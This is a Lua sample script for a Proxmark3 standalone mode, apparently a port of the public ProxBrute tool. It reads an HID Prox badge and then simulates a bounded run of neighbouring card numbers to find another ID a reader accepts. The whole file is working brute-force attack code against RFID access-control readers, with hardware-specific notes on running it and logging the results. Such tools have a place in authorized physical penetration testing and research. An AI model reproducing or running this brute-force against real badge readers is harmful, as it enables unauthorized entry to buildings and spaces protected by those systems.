-- LF_LUA sample: HID ProxII brute-force (ProxBrute, Brad Antoniewicz).
-- Put an HID Prox card (or a T55x7 cloned as HID) on the antenna and run:
--   hw standalone -b hid_brute
-- Reads one HID card, then simulates a descending run of card numbers below it
-- (the original ProxBrute idea: walk to another ID once you have a valid one).
--
-- PM5 note: the C ProxBrute sweeps for as long as you HOLD the button, but a
-- multi-second hold powers the PM5 off at the PMIC. So this port reads with no
-- button and sweeps a bounded count on its own; a short button click aborts it.
--
-- BWM note: on battery/PMIC-powered BWM units the LF sim disrupts the USB link,
-- so live pm3.print output over USB stops after the first sim. Progress is
-- therefore recorded with pm3.log() into a persistent RAM buffer instead; read
-- it back on the host after the mode exits with:  hw lualog
-- The LEDs still give live feedback, and the final triple-blink means done.

local COUNT  = 8        -- how many IDs to try below the read value
local CYCLES = 10       -- full HID frames per ID (a few hundred ms), then advance
                        -- (samyrun passes a huge count to sim "until interrupted";
                        -- here a small count makes each sim self-terminate so the
                        -- sweep moves on by itself)

pm3.lf_init()
pm3.led(pm3.LED_A)

-- read phase: block until a non-zero HID card is seen
local hi, lo
repeat
    hi, lo = pm3.hid_read()
    if pm3.host_waiting() then pm3.ledsoff(); return end
until (hi ~= 0 or lo ~= 0)
pm3.ledsoff()
pm3.log(string.format("read   %x%08x", hi, lo))

-- brute phase: decrement lo, simulate each ID briefly
pm3.led(pm3.LED_C)
-- host_waiting() is not polled here: right after an LF sim it can read true
-- spuriously (the sim disrupts the USB/BWM link), which would abort the sweep.
-- The bounded COUNT and a short button click are the aborts instead.
local tried = 0
local id = lo - 1
while id > 0 and tried < COUNT do
    if pm3.button() == "click" then break end
    pm3.log(string.format("try    %x%08x", hi, id))
    pm3.hid_sim(0, hi, id, 0, CYCLES)
    pm3.delay(100)
    id = id - 1
    tried = tried + 1
end
pm3.ledsoff()

pm3.log(string.format("hid_brute: done, %d IDs simulated", tried))
for i = 1, 3 do pm3.led(pm3.LED_D); pm3.delay(300); pm3.ledsoff(); pm3.delay(150) end
